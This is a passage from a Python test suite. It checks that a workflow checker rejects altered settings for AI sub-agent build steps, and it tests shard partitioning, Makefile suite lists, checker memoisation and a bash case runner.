            (env_dropped("CLAUDE_CODE_MAX_SUBAGENT_SPAWN_DEPTH"),
             "the model step's inline settings in `%(job)s` are exactly the read fence, the three sub-agent"),
            (env_dropped("CLAUDE_AGENT_SDK_DISABLE_BUILTIN_AGENTS"),
             "the model step's inline settings in `%(job)s` are exactly the read fence, the three sub-agent"),
            # A referee carries the three variables on its step as well, so
            # moving them there is refused by the settings pin alone.
            (env_on_the_step, "the model step's inline settings in `%(job)s` are exactly the read fence, the")),
            SANDBOX_JOBS)


class EpicReproduction(Checker):
    """An epic lot owing a RED run is built by lot-builder-opus — lot-builder
    on the review model at xhigh — so an epic lot and a single issue owing a
    reproduction are built alike."""

    def test_the_reproduction_builder_moved_or_dropped_is_rejected(self):
        def args(w, old, new):
            st = claude_step(w, "agent-epic")
            self.assertIn(old, st["with"]["claude_args"])
            st["with"]["claude_args"] = st["with"]["claude_args"].replace(old, new, 1)

        opus_spec = '"effort":"xhigh","model":"${{ env.AGENT_REVIEW_MODEL }}","maxTurns":300'

        def repro_builder_on_dev(w):
            args(w, opus_spec, '"effort":"xhigh","model":"${{ env.AGENT_DEV_MODEL }}","maxTurns":300')

        def repro_builder_high(w):
            args(w, opus_spec, '"effort":"high","model":"${{ env.AGENT_REVIEW_MODEL }}","maxTurns":300')

        def repro_builder_tools(w):
            args(w, opus_spec + "}", opus_spec + ',"tools":["Read"]}')

        def repro_builder_prompt(w):
            st = claude_step(w, "agent-epic")
            a = st["with"]["claude_args"]
            at = a.index('"lot-builder-opus":')
            st["with"]["claude_args"] = a[:at] + a[at:].replace("You build exactly one lot", "You build one lot", 1)

        def repro_builder_gone(w):
            st = claude_step(w, "agent-epic")
            a = st["with"]["claude_args"]
            start = a.index(',"lot-builder-opus":')
            end = a.index(',"lot-reviewer":')
            st["with"]["claude_args"] = a[:start] + a[end:]

        def fourth_builder(w):
            args(w, ',"lot-reviewer":', ',"lot-builder-max":{"description":"x","prompt":"x","effort":"max",'
                 '"model":"${{ env.AGENT_REVIEW_MODEL }}","maxTurns":300},"lot-reviewer":')

        def repro_builder_ungranted(w):
            args(w, "Agent(lot-builder-opus),", "")

        def choice_dropped(w):
            st = claude_step(w, "agent-epic")
            self.assertIn("lot-builder-opus for a lot whose entry", st["with"]["prompt"])
            st["with"]["prompt"] = st["with"]["prompt"].replace(
                "lot-builder-opus for a lot whose entry", "lot-builder-opus for a lot whose brief", 1)

        self.cases(((repro_builder_on_dev, "sub-agent `lot-builder-opus` runs its role's model"),
                    (repro_builder_high, "sub-agent `lot-builder-opus` runs at effort xhigh"),
                    (repro_builder_tools, "sub-agent `lot-builder-opus` has exactly its keys"),
                    (repro_builder_prompt, "the same prompt and turn budget"),
                    (repro_builder_gone, "defines exactly lot-builder, lot-builder-opus and lot-reviewer"),
                    (fourth_builder, "defines exactly lot-builder, lot-builder-opus and lot-reviewer"),
                    (repro_builder_ungranted, "exactly agent's grant plus the lot tools"),
                    (choice_dropped, "spawns lot-builder-opus for a lot plan.json marks")))

    def test_report_names_the_reproduction_builder_of_an_epic(self):
        calls = Report.run_report(self, PR_URL="https://example.invalid/pr/1", EPIC="true", RUNTIME="claude",
                                  LOTS="1 2")
        self.assertIn("built on `claude-sonnet-5-5`, a lot that owes a RED run briefed to `claude-opus-5-5`", calls)


def shard(suite, spec):
    """Keep every n-th test of `suite`, by sorted id, for shard `i/n`: the
    shards partition the suite, so `make harness` runs them at once and their
    union is the whole of it. A spec that is not i/n with 0 <= i < n exits."""
    try:
        i, n = (int(x) for x in spec.split("/"))
    except ValueError:
        i, n = -1, 0
    if not 0 <= i < n:
        raise SystemExit("AGENT_REGRESSIONS_SHARD must be i/n with 0 <= i < n, got %r" % spec)

    def flat(s):
        for t in s:
            yield from (flat(t) if isinstance(t, unittest.TestSuite) else (t,))
    tests = sorted(flat(suite), key=lambda t: t.id())
    return unittest.TestSuite(t for k, t in enumerate(tests) if k % n == i)


class Shards(unittest.TestCase):
    """make harness runs this suite as HARNESS_SHARDS shards (skeleton.mk)."""

    def ids(self, suite):
        return [t.id() for t in suite]

    def test_the_shards_partition_the_suite(self):
        whole = unittest.defaultTestLoader.loadTestsFromModule(sys.modules[__name__])
        everything = sorted(self.ids(shard(whole, "0/1")))
        self.assertGreater(len(everything), 1)
        for n in (2, 3, 4, 7):
            with self.subTest(n=n):
                parts = [self.ids(shard(whole, "%d/%d" % (i, n))) for i in range(n)]
                union = sorted(t for part in parts for t in part)
                self.assertEqual(union, everything, "the shards' union is the suite")
                self.assertEqual(len(union), len(set(union)), "no test runs in two shards")

    def evaluate_with_makefile(self, text):
        """The real checker, reading `text` as skeleton.mk (it opens the file
        with open(), not Path.read_text)."""
        mk = ROOT / "skeleton.mk"
        real_open = open

        def opened(path, *args, **kwargs):
            return io.StringIO(text) if Path(path) == mk else real_open(path, *args, **kwargs)

        with patch("builtins.open", opened):
            return evaluate_files({mk: text})

    def test_a_harness_suite_list_that_drops_suites_is_rejected(self):
        """Make carries a comment across a backslash continuation, so one `#`
        in HARNESS_SUITES drops every suite after it while their names stay in
        the text; and a recipe naming the variable only in a comment runs none."""
        text = (ROOT / "skeleton.mk").read_text()
        entry = '\t"bash .github/agent-pick-token.test.sh" \\\n'
        expand = "\tset -- $(HARNESS_SUITES);"
        self.assertIn(entry, text)
        self.assertIn(expand, text)
        status, output = self.evaluate_with_makefile(text)
        self.assertEqual(status, 0, "\n".join(ln for ln in output.splitlines() if "FAIL" in ln))
        for label, mutated in (("a commented entry", text.replace(entry, "\t# " + entry.lstrip("\t"), 1)),
                               ("the expansion only in a comment",
                                text.replace(expand, "\t@# $(HARNESS_SUITES)\n\tset -- ;", 1))):
            with self.subTest(label):
                status, output = self.evaluate_with_makefile(mutated)
                failures = [line for line in output.splitlines() if "FAIL" in line]
                self.assertNotEqual(status, 0, output)
                self.assertTrue(any("expands HARNESS_SUITES on a command line" in line for line in failures),
                                "\n".join(failures))

    def test_the_checker_memo_never_hides_a_mutant(self):
        """The checker keeps command_words, run_cases and the boundary probe
        for the life of the interpreter. Warmed on the checked-in workflow, a
        mutant that changes one line must still fail, and the clean workflow
        still pass after it: a memo keyed on less than its whole input would
        answer the mutant with the clean verdict, or the reverse."""
        def pushes_main(w):
            st = step(w, "publish", "build")
            st["run"] = st["run"] + "\ngit push origin HEAD:refs/heads/main\n"
        self.assertEqual(evaluate(BASE)[0], 0)
        status, output = evaluate(mutated(pushes_main))
        self.assertNotEqual(status, 0, "a mutant passed with the memo warm")
        self.assertEqual(evaluate(BASE)[0], 0, "the clean workflow failed after a mutant")

    def test_command_words_hands_each_caller_its_own_lists(self):
        namespace = {"__name__": "checker"}
        with patch.object(sys, "argv", [str(SUITE), str(ROOT)]), contextlib.redirect_stdout(io.StringIO()):
            try:
                exec(CHECKER, namespace)
            except SystemExit:
                pass
        words = namespace["command_words"]
        first = words("git push origin HEAD")
        first[0][1].append("--force")
        self.assertEqual(words("git push origin HEAD"), [("git", ["git", "push", "origin", "HEAD"])])

    def test_run_cases_runs_a_script_no_argv_string_could_carry(self):
        """run_cases hands bash its script as a file: a script past Linux's
        128 KiB cap on one argv string (and, at 2 MiB, past macOS's cap on the
        whole argv) still runs every case, where `bash -c` read every case as
        unrun — a downstream-project's draft matrix did, on CI alone."""
        namespace = {"__name__": "checker"}
        with patch.object(sys, "argv", [str(SUITE), str(ROOT)]), contextlib.redirect_stdout(io.StringIO()):
            try:
                exec(CHECKER, namespace)
            except SystemExit:
                pass
        run = 'echo "ran=$CASE" >> "$GITHUB_OUTPUT"\n# ' + "x" * (2 * 1024 * 1024) + "\n"
        ran = namespace["_run_cases"](run, [{"CASE": "a"}, {"CASE": "b"}], None, "")
        self.assertEqual(ran, [(0, ["ran=a"], []), (0, ["ran=b"], [])])

    def test_a_malformed_shard_spec_exits(self):
        whole = unittest.defaultTestLoader.loadTestsFromModule(sys.modules[__name__])
        for spec in ("4/4", "-1/4", "0/0", "1", "a/b", "1/2/3", ""):
            with self.subTest(spec=spec), self.assertRaises(SystemExit):
                shard(whole, spec)


if __name__ == "__main__":
    spec = os.environ.get("AGENT_REGRESSIONS_SHARD", "")
    if spec and len(sys.argv) == 1:
        whole = unittest.defaultTestLoader.loadTestsFromModule(sys.modules[__name__])
        suite = shard(whole, spec)
        if not suite.countTestCases():
            # A shard that selects nothing is a failure, never a green skip,
            # and the cause is the knob, not the suite.
            sys.exit("shard %s selects no test: HARNESS_SHARDS=%s exceeds the suite's test count (%d)"
                     % (spec, spec.split("/")[1], whole.countTestCases()))
        result = unittest.TextTestRunner(verbosity=2).run(suite)
        sys.exit(0 if result.wasSuccessful() and result.testsRun else 1)
    unittest.main(verbosity=2)
